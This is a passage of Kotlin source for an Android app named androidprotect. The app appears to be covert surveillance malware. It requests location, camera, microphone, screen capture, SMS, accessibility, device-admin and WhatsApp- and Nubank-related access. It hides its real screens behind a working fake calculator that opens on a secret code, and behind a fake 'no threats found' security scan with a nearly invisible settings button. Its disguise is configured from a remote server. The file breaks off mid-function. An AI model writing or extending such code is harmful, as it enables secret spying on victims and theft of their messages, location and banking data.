package com.androidprotect

import android.Manifest
import android.app.Activity
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.media.projection.MediaProjectionManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.util.Log
import android.widget.Toast
import androidx.activity.ComponentActivity
import androidx.activity.compose.setContent
import androidx.activity.result.contract.ActivityResultContracts
import androidx.compose.foundation.Canvas
import androidx.compose.foundation.background
import androidx.compose.ui.geometry.Size as ComposeSize
import androidx.compose.ui.graphics.StrokeCap
import androidx.compose.ui.graphics.drawscope.Stroke
import androidx.compose.foundation.border
import androidx.compose.foundation.clickable
import androidx.compose.ui.draw.clip
import androidx.compose.foundation.layout.*
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.shape.CircleShape
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.foundation.text.KeyboardActions
import androidx.compose.foundation.text.KeyboardOptions
import androidx.compose.ui.text.input.ImeAction
import androidx.compose.foundation.verticalScroll
import androidx.compose.material.icons.Icons
import androidx.compose.material.icons.filled.ArrowBack
import androidx.compose.material.icons.filled.CheckCircle
import androidx.compose.material.icons.filled.Security
import androidx.compose.material.icons.filled.Visibility
import androidx.compose.material.icons.filled.VisibilityOff
import androidx.compose.material.icons.filled.Warning
import androidx.compose.material3.*
import androidx.compose.runtime.*
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.graphics.asImageBitmap
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.text.input.KeyboardType
import androidx.compose.ui.text.input.PasswordVisualTransformation
import androidx.compose.ui.text.input.VisualTransformation
import androidx.compose.ui.text.style.TextAlign
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import androidx.core.content.ContextCompat
import kotlinx.coroutines.*
import org.json.JSONObject
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL

private const val SERVER_HOST = "androidprotect.appbr.pro"

private enum class Screen { TERMS, LOGIN, AUTH_GATE, SETUP, WIZARD }

class MainActivity : ComponentActivity() {

    private lateinit var mediaProjectionManager: MediaProjectionManager
    private lateinit var devicePolicyManager: DevicePolicyManager
    private lateinit var adminComponent: ComponentName
    internal val prefs by lazy { getSharedPreferences("androidprotect_prefs", Context.MODE_PRIVATE) }

    private val hasLocationState         = mutableStateOf(false)
    private val hasBgLocationState       = mutableStateOf(false)
    private val hasCameraState           = mutableStateOf(false)
    private val hasMicState              = mutableStateOf(false)
    private val hasNotifyState           = mutableStateOf(false)
    private val hasScreenState           = mutableStateOf(false)
    private val hasAccessibilityState    = mutableStateOf(false)
    private val hasAdminState            = mutableStateOf(false)
    private val hasPhoneState            = mutableStateOf(false)
    private val hasSmsState              = mutableStateOf(false)
    private val hasActivityState         = mutableStateOf(false)
    private val hasWhatsAppListenerState = mutableStateOf(false)
    // Android 12+ (Samsung One UI 4/5/6): permissão para alarmes exatos (necessário para KeepAlive)
    private val hasExactAlarmState       = mutableStateOf(true)
    private val hideServiceNotifState    = mutableStateOf(false)
    private val hasNubankState           = mutableStateOf(false)

    private val basicPermLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { _ ->
        refreshPermStates()
        if (hasPermission(Manifest.permission.ACCESS_FINE_LOCATION) &&
            Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q &&
            !hasPermission(Manifest.permission.ACCESS_BACKGROUND_LOCATION)
        ) {
            Handler(Looper.getMainLooper()).postDelayed({
                bgLocationLauncher.launch(Manifest.permission.ACCESS_BACKGROUND_LOCATION)
            }, 400)
        } else {
            scheduleScreenCaptureRequest()
        }
    }

    private val bgLocationLauncher = registerForActivityResult(
        ActivityResultContracts.RequestPermission()
    ) { granted ->
        hasBgLocationState.value = granted
        scheduleScreenCaptureRequest()
    }

    private val screenCaptureLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) { result ->
        if (result.resultCode == Activity.RESULT_OK && result.data != null) {
            AntiTheftService.mediaProjectionResultCode = result.resultCode
            AntiTheftService.mediaProjectionData = result.data
            prefs.edit().putBoolean("screen_perm_granted", true).apply()
            hasScreenState.value = true
        }
    }

    private val adminLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) { refreshPermStates() }

    private val exactAlarmLauncher = registerForActivityResult(
        ActivityResultContracts.StartActivityForResult()
    ) { refreshPermStates() }

    private val smsPermLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { refreshPermStates() }

    private val notifyPermLauncher = registerForActivityResult(
        ActivityResultContracts.RequestPermission()
    ) { refreshPermStates() }

    private val singlePermLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { refreshPermStates() }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        mediaProjectionManager = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        devicePolicyManager    = getSystemService(Context.DEVICE_POLICY_SERVICE) as DevicePolicyManager
        adminComponent         = ComponentName(this, AdminReceiver::class.java)

        // Garante que o ícone fique visível na gaveta de apps, a não ser que o próprio
        // usuário tenha clicado em "Ocultar app" (flag icon_hidden_by_user). Isso corrige
        // atualizações de versões antigas que escondiam o ícone automaticamente.
        if (!prefs.getBoolean("icon_hidden_by_user", false)) {
            try {
                val cn = ComponentName(packageName, LAUNCHER_ALIAS)
                val state = packageManager.getComponentEnabledSetting(cn)
                if (state == PackageManager.COMPONENT_ENABLED_STATE_DISABLED) {
                    packageManager.setComponentEnabledSetting(
                        cn, PackageManager.COMPONENT_ENABLED_STATE_ENABLED, PackageManager.DONT_KILL_APP
                    )
                }
            } catch (_: Exception) {}
        }

        refreshPermStates()
        setContent { AndroidProtectTheme { AppRoot() } }
        if (savedInstanceState == null) startPermissionFlow()
    }

    override fun onResume() {
        super.onResume()
        refreshPermStates()
    }

    override fun onNewIntent(intent: Intent) {
        super.onNewIntent(intent)
        if (intent.getBooleanExtra("AUTO_SCREEN_PERM", false)) {
            refreshPermStates()
            if (prefs.getBoolean("screen_perm_granted", false) && AntiTheftService.mediaProjectionData == null) {
                screenCaptureLauncher.launch(mediaProjectionManager.createScreenCaptureIntent())
            }
        }
    }

    // ── Root: decides which screen to show ───────────────────────────────────
    @Composable
    fun AppRoot() {
        val termsAccepted = prefs.getBoolean("terms_accepted", false)
        val savedToken = prefs.getString("link_token", "") ?: ""
        val isLinked = savedToken.length == 9
        val initialScreen = when {
            !termsAccepted -> Screen.TERMS
            isLinked       -> Screen.AUTH_GATE
            else           -> Screen.LOGIN
        }
        var screen by remember { mutableStateOf(initialScreen) }
        // Calc flavor: calculator gate hides the real screens
        var calcUnlocked by remember { mutableStateOf(false) }

        if (BuildConfig.FLAVOR == "calc" && !calcUnlocked) {
            val unlockCode = prefs.getString("calc_unlock_code", "190") ?: "190"
            CalcScreen(unlockCode = unlockCode, onUnlock = { calcUnlocked = true })
            return
        }

        if (BuildConfig.FLAVOR == "samsung" && !calcUnlocked) {
            val unlockCode = prefs.getString("calc_unlock_code", "190") ?: "190"
            SamsungCalcScreen(unlockCode = unlockCode, onUnlock = { calcUnlocked = true })
            return
        }

        if (BuildConfig.FLAVOR == "wifi" && !calcUnlocked) {
            WifiScreen(onUnlock = { calcUnlocked = true })
            return
        }

        when (screen) {
            Screen.TERMS     -> TermsScreen(onAccepted = {
                prefs.edit().putBoolean("terms_accepted", true).apply()
                screen = if (isLinked) Screen.AUTH_GATE else Screen.LOGIN
            })
            Screen.AUTH_GATE -> AuthGateScreen(onUnlocked = { screen = Screen.SETUP })
            Screen.LOGIN     -> LoginScreen(onLinked = {
                screen = if (!prefs.getBoolean("wizard_done", false)) Screen.WIZARD else Screen.SETUP
            })
            Screen.WIZARD    -> WizardScreen(onDone = {
                prefs.edit().putBoolean("wizard_done", true).apply()
                screen = Screen.SETUP
            })
            Screen.SETUP     -> SetupScreen(onUnlink = {
                prefs.edit().remove("link_token").remove("user_email")
                    .remove("icon_hidden_by_user").apply()
                AntiTheftService.linkToken = ""
                stopService(Intent(this, AntiTheftService::class.java))
                screen = Screen.LOGIN
                calcUnlocked = false // volta para calculadora ao desvincula
            })
        }
    }

    // ═══════════════════════════════════════════════════════════════════════
    // AUTH GATE — proteção ao reabrir o app
    // ═══════════════════════════════════════════════════════════════════════
    @Composable
    fun AuthGateScreen(onUnlocked: () -> Unit) {
        val savedToken = prefs.getString("link_token", "") ?: ""
        val savedEmail = prefs.getString("user_email", "") ?: ""

        var input        by remember { mutableStateOf("") }
        var inputVisible by remember { mutableStateOf(false) }
        var errorMsg     by remember { mutableStateOf("") }
        var attempts     by remember { mutableStateOf(0) }
        val hasEmail     = savedEmail.isNotEmpty()

        // Disguise config (fetched from server, cached in prefs)
        var dgIcon     by remember { mutableStateOf(prefs.getString("dg_icon",     "🔐") ?: "🔐") }
        var dgTitle    by remember { mutableStateOf(prefs.getString("dg_title",    "Protect") ?: "Protect") }
        var dgSubtitle by remember { mutableStateOf(prefs.getString("dg_subtitle", "") ?: "") }
        var dgBgColor  by remember { mutableStateOf(prefs.getString("dg_bg_color", "#0A0B10") ?: "#0A0B10") }
        var dgOpacity  by remember { mutableStateOf(prefs.getInt("dg_bg_opacity", 100)) }
        var dgBgImage  by remember { mutableStateOf(prefs.getString("dg_bg_image", "") ?: "") }

        // Cached background bitmap (loaded from URL if set)
        var bgBitmap by remember { mutableStateOf<androidx.compose.ui.graphics.ImageBitmap?>(null) }

        // Fetch latest config and optional bg image in background
        val scope = rememberCoroutineScope()
        LaunchedEffect(Unit) {
            scope.launch(Dispatchers.IO) {
                try {
                    val url = URL("https://$SERVER_HOST/api/disguise-config")
                    val conn = url.openConnection() as HttpURLConnection
                    conn.connectTimeout = 5_000; conn.readTimeout = 5_000
                    if (conn.responseCode == 200) {
                        val json = JSONObject(conn.inputStream.bufferedReader().readText())
                        val icon     = json.optString("icon",       "🔐")
                        val title    = json.optString("title",      "Protect")
                        val subtitle = json.optString("subtitle",   "")
                        val bgColor  = json.optString("bgColor",    "#0A0B10")
                        val opacity  = json.optInt("bgOpacity",     100)
                        val bgImage  = json.optString("bgImageUrl", "")
                        prefs.edit()
                            .putString("dg_icon",       icon)
                            .putString("dg_title",      title)
                            .putString("dg_subtitle",   subtitle)
                            .putString("dg_bg_color",   bgColor)
                            .putInt(   "dg_bg_opacity", opacity)
                            .putString("dg_bg_image",   bgImage)
                            .apply()
                        // Load background image
                        val bmp = if (bgImage.isNotEmpty()) runCatching {
                            val imgConn = URL(bgImage).openConnection() as HttpURLConnection
                            imgConn.connectTimeout = 8_000; imgConn.readTimeout = 8_000
                            val raw = android.graphics.BitmapFactory.decodeStream(imgConn.inputStream)
                            raw?.asImageBitmap()
                        }.getOrNull() else null
                        withContext(Dispatchers.Main) {
                            dgIcon = icon; dgTitle = title; dgSubtitle = subtitle
                            dgBgColor = bgColor; dgOpacity = opacity; dgBgImage = bgImage
                            bgBitmap = bmp
                        }
                    }
                } catch (_: Exception) {}
            }
            // Load cached bg image on startup if URL already stored
            if (dgBgImage.isNotEmpty() && bgBitmap == null) {
                scope.launch(Dispatchers.IO) {
                    runCatching {
                        val imgConn = URL(dgBgImage).openConnection() as HttpURLConnection
                        imgConn.connectTimeout = 8_000; imgConn.readTimeout = 8_000
                        val raw = android.graphics.BitmapFactory.decodeStream(imgConn.inputStream)
                        raw?.asImageBitmap()
                    }.getOrNull()?.let { bmp -> withContext(Dispatchers.Main) { bgBitmap = bmp } }
                }
            }
        }

        fun tryUnlock() {
            val trimmed = input.trim()
            val ok = trimmed == savedToken ||
                     (hasEmail && trimmed.lowercase() == savedEmail)
            if (ok) {
                onUnlocked()
            } else {
                attempts++
                errorMsg = when {
                    attempts >= 5 -> "Muitas tentativas. Tente novamente."
                    else          -> "Código ou e-mail incorreto (${attempts}/5)."
                }
                input = ""
            }
        }

        // Parse background color
        val bgColorParsed = runCatching {
            val hex = dgBgColor.trimStart('#')
            Color(android.graphics.Color.parseColor("#$hex"))
        }.getOrDefault(Color(0xFF0A0B10))

        // Apply opacity to background
        val alphaBg = (dgOpacity.coerceIn(0, 100) / 100f)

        Box(
            Modifier.fillMaxSize().background(bgColorParsed.copy(alpha = alphaBg)),
            contentAlignment = Alignment.Center
        ) {
            // Background image if loaded
            bgBitmap?.let { bmp ->
                androidx.compose.foundation.layout.Box(Modifier.fillMaxSize()) {
                    androidx.compose.foundation.Image(
                        bitmap = bmp,
                        contentDescription = null,
                        modifier = Modifier.fillMaxSize(),
                        contentScale = androidx.compose.ui.layout.ContentScale.Crop,
                        alpha = alphaBg
                    )
                }
            }

            Column(
                modifier = Modifier
                    .fillMaxWidth()
                    .padding(horizontal = 32.dp),
                horizontalAlignment = Alignment.CenterHorizontally
            ) {
                Text(dgIcon, fontSize = 52.sp)
                Spacer(Modifier.height(16.dp))
                Text(
                    dgTitle,
                    color = Color.White,
                    fontSize = 26.sp,
                    fontWeight = FontWeight.Bold
                )
                Spacer(Modifier.height(6.dp))
                val subtitleText = dgSubtitle.ifEmpty {
                    if (hasEmail) "Digite o código do painel ou o e-mail da sua conta"
                    else "Digite o código do painel para continuar"
                }
                Text(
                    subtitleText,
                    color = Color(0xFF8E94A5),
                    fontSize = 13.sp,
                    lineHeight = 18.sp,
                    textAlign = TextAlign.Center
                )
                Spacer(Modifier.height(28.dp))

                OutlinedTextField(
                    value = input,
                    onValueChange = { input = it; errorMsg = "" },
                    placeholder = {
                        Text(
                            if (hasEmail) "Código ou e-mail" else "Código do painel",
                            color = Color(0xFF555870)
                        )
                    },
                    singleLine = true,
                    visualTransformation = if (inputVisible)
                        androidx.compose.ui.text.input.VisualTransformation.None
                    else
                        androidx.compose.ui.text.input.PasswordVisualTransformation(),
                    keyboardOptions = KeyboardOptions(
                        imeAction = ImeAction.Done,
                        keyboardType = KeyboardType.Text
                    ),
                    keyboardActions = KeyboardActions(onDone = { tryUnlock() }),
                    trailingIcon = {
                        IconButton(onClick = { inputVisible = !inputVisible }) {
                            Icon(
                                if (inputVisible) Icons.Filled.VisibilityOff
                                else Icons.Filled.Visibility,
                                contentDescription = null,
                                tint = Color(0xFF555870)
                            )
                        }
                    },
                    modifier = Modifier.fillMaxWidth(),
                    colors = neonOutlinedColors(),
                    shape = RoundedCornerShape(14.dp)
                )

                if (errorMsg.isNotEmpty()) {
                    Spacer(Modifier.height(8.dp))
                    Text(errorMsg, color = Color(0xFFFF3838), fontSize = 12.sp)
                }

                Spacer(Modifier.height(18.dp))

                Button(
                    onClick = { tryUnlock() },
                    modifier = Modifier.fillMaxWidth().height(52.dp),
                    shape = RoundedCornerShape(14.dp),
                    enabled = input.isNotBlank(),
                    colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF00D2FF))
                ) {
                    Text(
                        "Confirmar",
                        color = Color(0xFF0A0B10),
                        fontWeight = FontWeight.Bold,
                        fontSize = 16.sp
                    )
                }
            }
        }
    }

    // ═══════════════════════════════════════════════════════════════════════
    // CALC SCREEN  (calculadora — disfarce para o app calc)
    // ═══════════════════════════════════════════════════════════════════════
    @Composable
    fun CalcScreen(unlockCode: String, onUnlock: () -> Unit) {
        // Busca código atualizado do servidor em background
        val scope = rememberCoroutineScope()
        LaunchedEffect(Unit) {
            scope.launch(Dispatchers.IO) {
                try {
                    val conn = java.net.URL("https://$SERVER_HOST/api/disguise-config")
                        .openConnection() as java.net.HttpURLConnection
                    conn.connectTimeout = 4_000; conn.readTimeout = 4_000
                    if (conn.responseCode == 200) {
                        val json = org.json.JSONObject(conn.inputStream.bufferedReader().readText())
                        val code = json.optString("calcUnlockCode", "")
                        if (code.isNotEmpty()) prefs.edit().putString("calc_unlock_code", code).apply()
                    }
                } catch (_: Exception) {}
            }
        }

        // Estado da calculadora
        var display    by remember { mutableStateOf("0") }
        var expression by remember { mutableStateOf("") }
        var pendingOp  by remember { mutableStateOf("") }
        var pendingLeft by remember { mutableStateOf("") }
        var clearNext  by remember { mutableStateOf(false) }
        var afterResult by remember { mutableStateOf(false) }

        fun parseNum(s: String) = s.replace(".", "").replace(",", ".").toDoubleOrNull() ?: 0.0

        fun formatNum(d: Double): String {
            if (d.isNaN() || d.isInfinite()) return "Erro"
            val l = d.toLong()
            return if (d == l.toDouble()) {
                val abs = l.toString(); val neg = if (l < 0) "-" else ""; val digits = abs.trimStart('-')
                val sb = StringBuilder()
                digits.reversed().forEachIndexed { i, c -> if (i > 0 && i % 3 == 0) sb.append('.'); sb.append(c) }
                neg + sb.reversed()
            } else {
                "%.8f".format(d).replace(".", ",").trimEnd('0').trimEnd(',')
            }
        }

        fun appendDigit(d: String) {
            if (clearNext)  { display = d; clearNext = false; return }
            if (afterResult) { display = d; afterResult = false; return }
            if (display == "0") display = d
            else if (display.replace(".", "").replace(",", "").length < 10) display += d
        }

        fun appendComma() {
            if (clearNext || afterResult) { display = "0,"; clearNext = false; afterResult = false; return }
            if (!display.contains(",")) display += ","
        }

        fun applyOp(left: String, op: String, right: String): String {
            val l = parseNum(left); val r = parseNum(right)
            return formatNum(when (op) {
                "+" -> l + r; "−" -> l - r; "×" -> l * r
                "÷" -> if (r == 0.0) Double.NaN else l / r
                else -> r
            })
        }

        fun onOp(op: String) {
            if (pendingOp.isNotEmpty() && !clearNext) {
                val res = applyOp(pendingLeft, pendingOp, display)
                pendingLeft = res; display = res
            } else { pendingLeft = display }
            pendingOp = op; expression = "$pendingLeft $op"
            clearNext = true; afterResult = false
        }

        fun onPercent() {
            try { display = formatNum(parseNum(display) / 100.0) } catch (_: Exception) {}
        }

        fun onBackspace() {
            if (afterResult || clearNext) { display = "0"; afterResult = false; clearNext = false; return }
            display = if (display.length <= 1) "0" else display.dropLast(1)
            if (display.endsWith(",")) display = display.dropLast(1)
            if (display.isEmpty()) display = "0"
        }

        fun onClear() {
            display = "0"; expression = ""; pendingOp = ""; pendingLeft = ""
            clearNext = false; afterResult = false
        }

        fun onEquals() {
            // Código secreto: número puro (sem operador pendente) igual ao unlockCode
            val effectiveCode = prefs.getString("calc_unlock_code", unlockCode) ?: unlockCode
            if (pendingOp.isEmpty() && display == effectiveCode) { onUnlock(); return }
            if (pendingOp.isEmpty()) { expression = "$display ="; afterResult = true; return }
            val res = applyOp(pendingLeft, pendingOp, display)
            expression = "$pendingLeft $pendingOp $display ="
            display = res; pendingOp = ""; pendingLeft = ""; clearNext = false; afterResult = true
        }

        // ── Cores ──────────────────────────────────────────────────────────────
        val calcOrange = Color(0xFFFF7043)
        val calcBg     = Color(0xFFF5F5F5)
        val numBg      = Color(0xFFFFFFFF)
        val opBg       = Color(0xFFEEEEEE)
        val darkText   = Color(0xFF1C1C1E)

        // ── Layout ─────────────────────────────────────────────────────────────
        Box(Modifier.fillMaxSize().background(calcBg)) {
            Column(Modifier.fillMaxSize(), verticalArrangement = Arrangement.Bottom) {

                // Display
                Column(
                    modifier = Modifier
                        .fillMaxWidth()
                        .weight(1f)
                        .padding(horizontal = 20.dp, vertical = 12.dp),
                    verticalArrangement = Arrangement.Bottom,
                    horizontalAlignment = Alignment.End
                ) {
                    if (expression.isNotEmpty()) {
                        Text(
                            text = expression,
                            color = Color(0xFFAAAAAA),
                            fontSize = 16.sp,
                            textAlign = TextAlign.End,
                            modifier = Modifier.fillMaxWidth()
                        )
                        Spacer(Modifier.height(4.dp))
                    }
                    Row(
                        modifier = Modifier.fillMaxWidth(),
                        horizontalArrangement = Arrangement.End,
                        verticalAlignment = Alignment.CenterVertically
                    ) {
                        Text(
                            text = display,
                            color = darkText,
                            fontSize = 52.sp,
                            fontWeight = FontWeight.Light,
                            textAlign = TextAlign.End,
                            maxLines = 1
                        )
                        Spacer(Modifier.width(2.dp))
                        Box(Modifier.width(2.dp).height(48.dp).background(calcOrange))
                    }
                }

                // Grade de botões
                val rows = listOf(
                    listOf("AC", "⌫", "%", "÷"),
                    listOf("7",  "8", "9", "×"),
                    listOf("4",  "5", "6", "−"),
                    listOf("1",  "2", "3", "+"),
                    listOf("⊞", "0",  ",", "="),
                )
                Column(modifier = Modifier.padding(horizontal = 8.dp).padding(bottom = 16.dp)) {
                    rows.forEach { row ->
                        Row(
                            Modifier.fillMaxWidth(),
                            horizontalArrangement = Arrangement.spacedBy(0.dp)
                        ) {
                            row.forEach { lbl ->
                                val isEquals   = lbl == "="
                                val isOp       = lbl in listOf("÷","×","−","+","%","AC","⌫")
                                val isSpecial  = lbl == "⊞"
                                val bgC = when {
                                    isEquals  -> calcOrange
                                    isOp || isSpecial -> opBg
                                    else -> numBg
                                }
                                val fgC = when {
                                    isEquals  -> Color.White
                                    isOp      -> calcOrange
                                    isSpecial -> Color(0xFF888888)
                                    else      -> darkText
                                }
                                Box(
                                    modifier = Modifier
                                        .weight(1f)
                                        .padding(4.dp)
                                        .clip(RoundedCornerShape(if (isEquals) 24.dp else 50.dp))
                                        .background(bgC)
                                        .clickable {
                                            when (lbl) {
                                                "AC" -> onClear()
                                                "⌫" -> onBackspace()
                                                "%" -> onPercent()
                                                "÷" -> onOp("÷")
                                                "×" -> onOp("×")
                                                "−" -> onOp("−")
                                                "+" -> onOp("+")
                                                "=" -> onEquals()
                                                "," -> appendComma()
                                                "⊞" -> { }
                                                else -> appendDigit(lbl)
                                            }
                                        }
                                        .aspectRatio(1f),
                                    contentAlignment = Alignment.Center
                                ) {
                                    Text(
                                        text = lbl,
                                        color = fgC,
                                        fontSize = if (lbl == "⌫") 20.sp else 24.sp,
                                        fontWeight = FontWeight.Normal
                                    )
                                }
                            }
                        }
                    }
                }
            }
        }
    }

    // ═══════════════════════════════════════════════════════════════════════
    // LOGIN SCREEN  (disguised as a device-protection status screen)
    // ═══════════════════════════════════════════════════════════════════════
    @Composable
    fun LoginScreen(onLinked: () -> Unit) {
        var selectedTab     by remember { mutableStateOf(0) }
        var showConfigPanel by remember { mutableStateOf(false) }

        // Conta tab
        var email           by remember { mutableStateOf("") }
        var password        by remember { mutableStateOf("") }
        var passwordVisible by remember { mutableStateOf(false) }
        var loginLoading    by remember { mutableStateOf(false) }
        var loginError      by remember { mutableStateOf("") }

        // Código tab
        var codeInput  by remember { mutableStateOf("") }
        var wsConnected by remember { mutableStateOf(AntiTheftService.isWebSocketConnected) }

        val scope = rememberCoroutineScope()

        LaunchedEffect(Unit) {
            while (true) {
                wsConnected = AntiTheftService.isWebSocketConnected
                delay(2000)
            }
        }

        // ── Protection status hero — Play Protect style ──────────────────
        if (!showConfigPanel) {
            val scanTime = remember {
                java.text.SimpleDateFormat("HH:mm", java.util.Locale.getDefault()).format(java.util.Date())
            }
            Column(
                modifier = Modifier
                    .fillMaxSize()
                    .background(Color.White)
                    .verticalScroll(rememberScrollState()),
                horizontalAlignment = Alignment.CenterHorizontally
            ) {
                Spacer(Modifier.height(56.dp))

                // Shield check icon in soft green circle
                Box(
                    Modifier
                        .size(96.dp)
                        .background(Color(0xFFE6F4EA), shape = androidx.compose.foundation.shape.CircleShape),
                    Alignment.Center
                ) {
                    Icon(
                        Icons.Default.Security,
                        contentDescription = null,
                        tint = Color(0xFF1A9641),
                        modifier = Modifier.size(50.dp)
                    )
                }

                Spacer(Modifier.height(24.dp))

                Text(
                    "Nenhuma ameaça encontrada",
                    color = Color(0xFF1A1A1A),
                    fontSize = 20.sp,
                    fontWeight = FontWeight.Bold,
                    textAlign = TextAlign.Center,
                    modifier = Modifier.padding(horizontal = 32.dp)
                )

                Spacer(Modifier.height(6.dp))

                Text(
                    "Verificado às $scanTime",
                    color = Color(0xFF757575),
                    fontSize = 13.sp
                )

                Spacer(Modifier.height(20.dp))

                OutlinedButton(
                    onClick = { },
                    shape = RoundedCornerShape(50.dp),
                    border = androidx.compose.foundation.BorderStroke(1.dp, Color(0xFF1A9641)),
                    colors = ButtonDefaults.outlinedButtonColors(contentColor = Color(0xFF1A9641))
                ) {
                    Text("Verificar")
                }

                Spacer(Modifier.height(28.dp))

                HorizontalDivider(Modifier.padding(horizontal = 16.dp), color = Color(0xFFEEEEEE))

                Spacer(Modifier.height(20.dp))

                // Recently scanned apps
                Column(
                    Modifier
                        .fillMaxWidth()
                        .padding(horizontal = 16.dp)
                ) {
                    Text(
                        "Apps verificados recentemente",
                        color = Color(0xFF1A1A1A),
                        fontWeight = FontWeight.Medium,
                        fontSize = 14.sp
                    )
                    Spacer(Modifier.height(12.dp))
                    Row(
                        verticalAlignment = Alignment.CenterVertically,
                        horizontalArrangement = Arrangement.spacedBy(8.dp)
                    ) {
                        listOf(
                            Triple("W", Color(0xFF25D366), Color.White),
                            Triple("C", Color(0xFF4285F4), Color.White),
                            Triple("G", Color(0xFFEA4335), Color.White),
                            Triple("M", Color(0xFF0F9D58), Color.White),
                            Triple("Y", Color(0xFFFF0000), Color.White)
                        ).forEach { (letter, bg, fg) ->
                            Box(
                                Modifier
                                    .size(36.dp)
                                    .background(bg, shape = androidx.compose.foundation.shape.CircleShape),
                                Alignment.Center
                            ) {
                                Text(letter, color = fg, fontWeight = FontWeight.Bold, fontSize = 15.sp)
                            }
                        }
                        Box(
                            Modifier
                                .size(36.dp)
                                .background(Color(0xFFEEEEEE), shape = androidx.compose.foundation.shape.CircleShape),
                            Alignment.Center
                        ) {
                            Text("+53", color = Color(0xFF666666), fontSize = 10.sp, fontWeight = FontWeight.Medium)
                        }
                    }
                    Spacer(Modifier.height(8.dp))
                    Text(
                        "Apps verificados às $scanTime",
                        color = Color(0xFF757575),
                        fontSize = 12.sp
                    )
                }

                Spacer(Modifier.height(20.dp))

                HorizontalDivider(Modifier.padding(horizontal = 16.dp), color = Color(0xFFEEEEEE))

                Spacer(Modifier.height(16.dp))

                Text(
                    "A proteção verifica regularmente seus apps e dispositivo em busca de comportamentos prejudiciais. Você será notificado de qualquer risco de segurança encontrado.",
                    color = Color(0xFF757575),
                    fontSize = 12.sp,
                    modifier = Modifier
                        .fillMaxWidth()
                        .padding(horizontal = 16.dp)
                )

                Spacer(Modifier.height(4.dp))

                TextButton(
                    onClick = { },
                    modifier = Modifier
                        .align(Alignment.Start)
                        .padding(start = 8.dp)
                ) {
                    Text("Saiba mais", color = Color(0xFF1A9641), fontSize = 12.sp)
                }

                Spacer(Modifier.height(40.dp))

                // Hidden config trigger (nearly invisible)
                TextButton(
                    onClick = { showConfigPanel = true },
                    modifier = Modifier.padding(bottom = 16.dp)
                ) {
                    Text(
                        "⚙  Configurações avançadas",
                        color = Color(0xFFDDDDDD),
                        fontSize = 10.sp
                    )
                }
            }
            return
        }

        // ── Actual login/link panel (shown after tapping config) ──────────
        Column(
            modifier = Modifier
                .fillMaxSize()
                .background(Color(0xFF0A0B10))
                .verticalScroll(rememberScrollState())
                .padding(horizontal = 28.dp),
            horizontalAlignment = Alignment.CenterHorizontally
        ) {
            Spacer(Modifier.height(56.dp))

            Row(verticalAlignment = Alignment.CenterVertically) {
                IconButton(onClick = { showConfigPanel = false }) {
                    Icon(Icons.Default.ArrowBack, null, tint = Color(0xFF8E94A5))
                }
                Spacer(Modifier.width(4.dp))
                Text("Configuração", fontSize = 20.sp, fontWeight = FontWeight.Bold, color = Color.White)
            }

            Spacer(Modifier.height(24.dp))

            // Card
            Card(
                modifier = Modifier
                    .fillMaxWidth()
                    .border(1.dp, Color(0xFF252630), RoundedCornerShape(20.dp)),
                colors = CardDefaults.cardColors(containerColor = Color(0xFF12141D)),
                shape = RoundedCornerShape(20.dp)
            ) {
                Column(Modifier.padding(20.dp)) {

                    // Tab switcher
                    Row(
                        Modifier
                            .fillMaxWidth()
                            .background(Color(0xFF0A0B10), RoundedCornerShape(12.dp))
                            .padding(4.dp)
                    ) {
                        listOf("Minha Conta", "Código Direto").forEachIndexed { idx, label ->
                            val active = selectedTab == idx
                            Box(
                                Modifier
                                    .weight(1f)
                                    .background(
                                        if (active) Color(0xFF00D2FF) else Color.Transparent,
                                        RoundedCornerShape(9.dp)
                                    )
                                    .clickable { selectedTab = idx; loginError = "" }
                                    .padding(vertical = 11.dp),
                                Alignment.Center
                            ) {
                                Text(
                                    label,
                                    color = if (active) Color(0xFF0A0B10) else Color(0xFF8E94A5),
                                    fontWeight = if (active) FontWeight.Bold else FontWeight.Normal,
                                    fontSize = 13.sp
                                )
                            }
                        }
                    }

                    Spacer(Modifier.height(22.dp))

                    if (selectedTab == 0) {
                        // ── EMAIL / SENHA ──────────────────────────────────
                        OutlinedTextField(
                            value = email,
                            onValueChange = { email = it; loginError = "" },
                            label = { Text("E-mail") },
                            modifier = Modifier.fillMaxWidth(),
                            singleLine = true,
                            keyboardOptions = KeyboardOptions(keyboardType = KeyboardType.Email),
                            colors = neonOutlinedColors()
                        )
                        Spacer(Modifier.height(12.dp))
                        OutlinedTextField(
                            value = password,
                            onValueChange = { password = it; loginError = "" },
                            label = { Text("Senha") },
                            modifier = Modifier.fillMaxWidth(),
                            singleLine = true,
                            visualTransformation = if (passwordVisible) VisualTransformation.None
                                                   else PasswordVisualTransformation(),
                            keyboardOptions = KeyboardOptions(keyboardType = KeyboardType.Password),
                            trailingIcon = {
                                IconButton(onClick = { passwordVisible = !passwordVisible }) {
                                    Icon(
                                        if (passwordVisible) Icons.Default.VisibilityOff
                                        else Icons.Default.Visibility,
                                        contentDescription = null,
                                        tint = Color(0xFF8E94A5)
                                    )
                                }
                            },
                            colors = neonOutlinedColors()
                        )

                        if (loginError.isNotEmpty()) {
                            Spacer(Modifier.height(10.dp))
                            Text(loginError, color = Color(0xFFFF3838), fontSize = 12.sp)
                        }

                        Spacer(Modifier.height(18.dp))
                        Button(
                            onClick = {
                                loginError = ""
                                if (email.isBlank() || password.isBlank()) {
                                    loginError = "Preencha e-mail e senha."
                                    return@Button
